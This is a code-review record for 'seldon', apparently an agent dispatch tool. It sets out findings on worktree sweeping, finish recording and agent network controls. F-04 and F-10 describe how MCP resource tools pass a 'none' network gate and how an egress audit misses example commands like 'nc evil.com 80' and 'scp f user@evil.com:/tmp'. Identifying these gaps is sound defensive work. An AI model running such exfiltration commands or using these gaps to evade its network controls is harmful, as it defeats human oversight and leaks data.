# REVIEW-012: 1389 changed lines of seldon's code merged since 6eb24625

**Task:** `cc_tasks/2026-12-04_REVIEW-012_review_1389_changed_lines_of_seldon_code_merged_since_6eb24625.md`. **Date:** 2026-12-04.
**Governing:** factory DN-007 and F-048 (merged code is reviewed by a session that did not write it), DN-016 (the work
bar), F-010 (a finding is an Issue). **Record:** `findings.yaml` (this directory), the reviewer's report
`reviewer_part1.md` (verbatim), the Issues' checkpoint `issues.jsonl`.

## What was covered

- **Range:** `main` from `6eb24625` (exclusive) to `246767c8`.
  - `246767c8` is an ancestor of `main` (`git merge-base --is-ancestor`, exit 0).
- **Counted files:** 12 files, 1389 added and deleted lines, re-counted by script to match the task:
  - `models/models.lock.yaml`
  - `scripts/sel112_sweep_dry_run.py`, `scripts/sel113_opt_ins.py`
  - `seldon/commands/{dispatch,dispatch_stations,dispatch_worktree}.py`
  - `seldon/core/{controls,optimistic,qc,returns,stations,sync}.py`
- **The change:** SEL-111 to SEL-116, SEL-119 and SEL-120:
  - parts and return closure at the merge;
  - the sweep that removes a finished tree whatever its branch's ancestry;
  - a held parallel pass running at one lane;
  - the Network header held at the tool gate, and the Bash egress audit;
  - a launch with no spend ceiling recorded;
  - R45's zero-finish baseline;
  - the session guard's HOME writers.
- **How the review ran:** one group and one diff (`/tmp/kestrel_1204/change_one.diff`, 1917 lines), read by one fresh
  general-purpose subagent. Its prompt, in order:
  - the scope paragraph, naming `CLAUDE.md` as the governing note;
  - factory's `review_prompt_change.md`, with the diff path filled in;
  - `review_prompt_generic.md`, verbatim.

  The reviewer ran no subagents and did not run the suite. It did not read `cc_tasks/`, `handoffs/` or
  `docs/evidence/`. It used 179k tokens over 43 tool uses, and its report is `reviewer_part1.md`. Lint: ruff is not
  installed; pyflakes on the changed modules reports only two command-registration imports, which already carry
  `noqa`.
- **What the reviewer read:** the disk at this worktree's base (`d14d5c7f`), which is later than the range's end.
  - Between `246767c8` and `d14d5c7f`, SEL-110, SEL-118 and SEL-123 to SEL-128 merged into `seldon/`.
  - They are first-time or fix code for the next REVIEW and are not reviewed here.
  - Every location in `findings.yaml` is a line at `d14d5c7f`, read live.

## How each finding was checked

I read the live line behind every finding.

- **F-04 and F-10:** confirmed by probe on 2026-12-04:
  - `network_refusal` returns `None` under `none` for `ReadMcpResourceTool` and `ListMcpResourcesTool`;
  - `egress_outside` returns `[]` for `ssh`, `scp`, `nc` and `python -c ... urlopen`, while `curl https://...` is
    caught.
- **F-01, F-02 and F-03:** confirmed on reading the call paths:
  - sweep's `== "merged"` and the four landed definitions;
  - `_run`, then `_read_egress`, then the unguarded `_emit`, before the lease drop at `dispatch_worktree.py:1068`;
  - `close_at_merge`'s driver calls, outside the `ReturnError` catch.
- **F-05 is rejected.** The held pass running at one lane, a station not live included, is the text of AD-037-R9 as
  amended on 2026-12-03 (register record 00506).
- **F-08 is rejected.** The reviewer's fix would probe this process's own group, which is always alive.
- **The rest:** confirmed on reading, or PLAUSIBLE where they rest on the reviewer's reading.
- **Merged reviewer findings:** L7-1 (four definitions of "landed") is F-01's root cause and merged into it. L4-1 (no
  test for the major findings) is a source of F-01 to F-04.

No finding repeats an earlier REVIEW's claim at the same place: I searched every `docs/reviews/*/findings.yaml` for
the functions and outcomes named.

## Classes and the work

No finding is of class `data_loss`, `unbounded_spend` or `operator_authority`, so nothing is fixed here.

- **F-06** (`git branch -d` on an ended task's branch) cannot lose a commit. `-d` deletes only a branch whose commits
  another ref holds.
- **F-04** (an MCP resource read past a `none` header) is a gate bypass. That is class `other` by the REVIEW-003 and
  REVIEW-005 precedent.
- **F-02 and F-03** lose a finish's record, not data. The work is committed on its branch, and a pass lands a dead
  supervisor's green work (AD-037-R30).

The four major findings go to two follow-up tasks:
- **SEL-135** takes F-01, F-02 and F-03: the landed predicate and the finish path.
- **SEL-136** takes F-04: the MCP resource tools.

The other nine findings are declined or recorded below the work bar:
- F-05 and F-08 are rejected with evidence.
- F-06, F-07 and F-09 to F-13 are `wont_fix` below the work bar (DN-016), each with its reason in the record.

## Findings

<!-- findings-table:begin -->
| Id | Severity | Verdict | Class | Location | Finding | Disposition |
|----|----|----|----|----|----|----|
| F-01 | major | CONFIRMED | other | `seldon/commands/dispatch_worktree.py:3350` | sweep() removes only trees whose dispatch_finished outcome is `merged`; a merge finished `parts_not_in_merge` (new in SEL-111, _finish_merged_parts_missing at :2715) or `return_unfiled` writes no worktree_kept, so neither sweep nor sweep_stale_kept (:3428 reads worktree_kept only) ever reaches its tree and a redrive cuts a new one: the leak SEL-112 (AD-034-R54) closed reopens for every merge whose completion waits. Root cause: "this finish landed on main" is defined in four places (stations.LANDED_OUTCOMES at stations.py:1382 with three outcomes, optimistic.LANDED_OUTCOMES at optimistic.py:86 and completion_gate.MERGED_FINISH_OUTCOMES at :49 with two, and sweep's literal "merged"), and SEL-111 updated one; no test sweeps a parts_not_in_merge tree | fixed by SEL-135; test `tests/test_sel135_landed_sweep_and_finish_path.py::test_a_merge_whose_completion_waits_loses_its_tree_and_keeps_its_branch` |
| F-02 | major | CONFIRMED | other | `seldon/commands/dispatch.py:3009` | _run calls _read_egress after the session's EXIT line and before returning its code; _read_egress guards only the log open (OSError, :3034), while read_events, controls.egress_outside and every _emit (store lock and append) are unguarded, so any failure there raises out of _run on every launch path; in the worktree supervisor that skips the session_pgid drop (dispatch_worktree.py:1068, REVIEW-003 F-05's pid-reuse guard) and finish_session, so the finish is not recorded and a pass reaps the task as a dead supervisor; no test makes the audit fail | fixed by SEL-135; test `tests/test_sel135_landed_sweep_and_finish_path.py::test_a_store_lock_timeout_while_recording_egress_still_returns_the_sessions_exit` |
| F-03 | major | CONFIRMED | other | `seldon/commands/dispatch_worktree.py:2806` | _file_return_at_merge catches only RT.ReturnError around close_at_merge, but close_at_merge's _recorded_answers (returns.py:943, a Neo4j read) and _close_each (graph writes) raise driver and transition errors unconverted; the outer file_return_at_merge (:2785) turns any Exception into a `return_unfiled` refusal, so a transient graph error during the closing blocks a merged task "return could not be read or written" although its return is filed, contrary to the comment at :2803 ("a closing that fails does not undo a filed return") | fixed by SEL-135; test `tests/test_sel135_landed_sweep_and_finish_path.py::test_a_non_return_error_while_closing_at_the_merge_leaves_the_return_filed` |
| F-04 | major | CONFIRMED | other | `seldon/core/controls.py:929` | network_refusal recognises MCP only by the `mcp__<server>__<tool>` name (mcp_server, :922), so Claude Code's ReadMcpResourceTool and ListMcpResourcesTool, which reach an MCP server named in tool_input["server"], are admitted under a `none` header (probe 2026-12-04, network_refusal(..., []) is None for both); the planted controls (_NETWORK_PLANTS) carry no plant for them, so the controls report the gate whole | fixed by SEL-136; test `tests/test_sel136_mcp_resource_tools.py::test_a_resource_tool_under_none_is_refused_naming_its_server` |
| F-05 | major | CONFIRMED | other | `seldon/commands/dispatch.py:1908` | A held pass (max_parallel above 1, opt-in not counting) now launches through the worktree supervisor at one lane even when the hold is `stations` (the worktree station not live), where it refused before; nothing in _pass falls back to the serial path for that hold | rejected: The behaviour is the accepted decision. AD-037-R9 as amended 2026-12-03 (docs/decisions/register/00506_seldon-ad-037-r9_amend.yaml) says a pass whose opt-in does not count, naming "a station not live" among the causes, "is not refused: it runs at one lane, classifying and reaping the worktree tasks already in flight and launching at most one". Changing it is a new decision, which this task may not make. The worktree station is also live by code today (stations_live() all True, the reviewer's own probe; SUPERVISOR_INSPECTOR is bound at module load). |
| F-06 | minor | CONFIRMED | other | `seldon/commands/dispatch_worktree.py:3474` | For an ended task's kept tree the only guard on its branch is `git branch -d`, whose rule (git-branch(1)) is merged into its upstream, or into HEAD when it has none, not merged into main as the docstring says; with the primary checkout's HEAD off main, or an upstream set, -d can delete a branch main does not contain, and the dry run (commits_beyond_main) then predicts a different outcome | wont_fix: recorded below the work bar (DN-016): no commit is lost, since -d deletes only a branch whose commits another ref (HEAD's branch or the upstream) still holds, so this is not data_loss; the primary checkout's HEAD is main in every dispatched pass, and no failing test shows a divergence |
| F-07 | minor | CONFIRMED | other | `seldon/core/stations.py:1437` | parts_in_merge counts an earlier launch's part_complete when contained(branch) holds; a kept branch that carries no commit beyond its base is trivially contained in main, so a Part recorded on a kept round that committed nothing counts toward the merge | wont_fix: recorded below the work bar (DN-016): a Part whose round committed nothing has no work for main to lack; the case needs a Part marked complete with no commit, and no failing test shows it |
| F-08 | minor | CONFIRMED | other | `seldon/commands/dispatch_worktree.py:3276` | _live_trees skips a lease this process holds entirely, including the process-group probes, so a tree whose lease this process holds is never protected by its recorded pgid or session_pgid | rejected: The skip is required, and the probe the reviewer would restore would always say alive. This process's own lease records `pgid: os.getpgrp()` (dispatch_worktree.py:1006), its own group. Probing it would keep every tree after its own merge. `session_pgid` is dropped at dispatch_worktree.py:1068, before finish_session runs sweep_after_merge, so it has nothing left to protect. The docstring at :3270 says so. |
| F-09 | minor | CONFIRMED | other | `seldon/core/dispatch.py:272` | The Network header's host grammar (_HOSTNAME_RE, RFC 1123) admits no `_`, so a plugin or claude.ai connector MCP server (e.g. plugin_wintermute_wintermute) can never be allowed, and local stdio MCP servers, which are not egress, are refused under `none` like remote ones | wont_fix: recorded below the work bar (DN-016): it fails closed (refuses, never admits); a server-name grammar or a local-server allow-list is a new decision on the Network header (AD-038-R44 as amended), not a defect |
| F-10 | minor | CONFIRMED | other | `seldon/core/controls.py:1088` | The Bash egress audit (egress_outside) misses ssh, scp (outside git), nc, rsync and interpreter strings (probe 2026-12-04, `ssh git@evil.com`, `scp f user@evil.com:/tmp`, `nc evil.com 80` and a python -c urlopen all give []), so silence reads as clean | wont_fix: recorded below the work bar (DN-016): the audit is stated as "an audit after the fact, not a hold" (seldon/core/controls.py:115; AD-038 ADDENDUM 24, SEL-115 Part B). The root fix is an OS-level egress control, which is a new decision. A word list cannot be made whole |
| F-11 | minor | PLAUSIBLE | other | `seldon/commands/dispatch.py:3137` | dispatch_launched.ceiling_absent is worked out from c4's declared_tokens, while the stop gate and inspector read spend_tokens over the Spend header (stations.py:1775), so the two records can disagree about one launch | wont_fix: recorded below the work bar (DN-016): both readings come from the same Spend header today and no failing test shows them disagree |
| F-12 | minor | CONFIRMED | other | `seldon/core/returns.py:887` | work_on_main reads dispatch.branch with its own "main" default instead of D.load_dispatch_config (the same pattern is already at :798), a second reading of the key | wont_fix: recorded below the work bar (DN-016): load_dispatch_config has no default (dispatch.branch is a required key, seldon/core/dispatch.py:1149), so in a dispatching project both read the same configured value; only a project with no dispatch block gets "main" here, where there is no dispatcher branch to disagree with. No failing test shows a difference |
| F-13 | note | CONFIRMED | other | `seldon/commands/dispatch_worktree.py:3303` | _tree_reading re-parses `git status --porcelain -z` inline beside WT.dirty_paths, running git status twice per tree | wont_fix: recorded below the work bar (DN-016): a duplicated parse with the same result, no behaviour shown wrong by a test |
<!-- findings-table:end -->
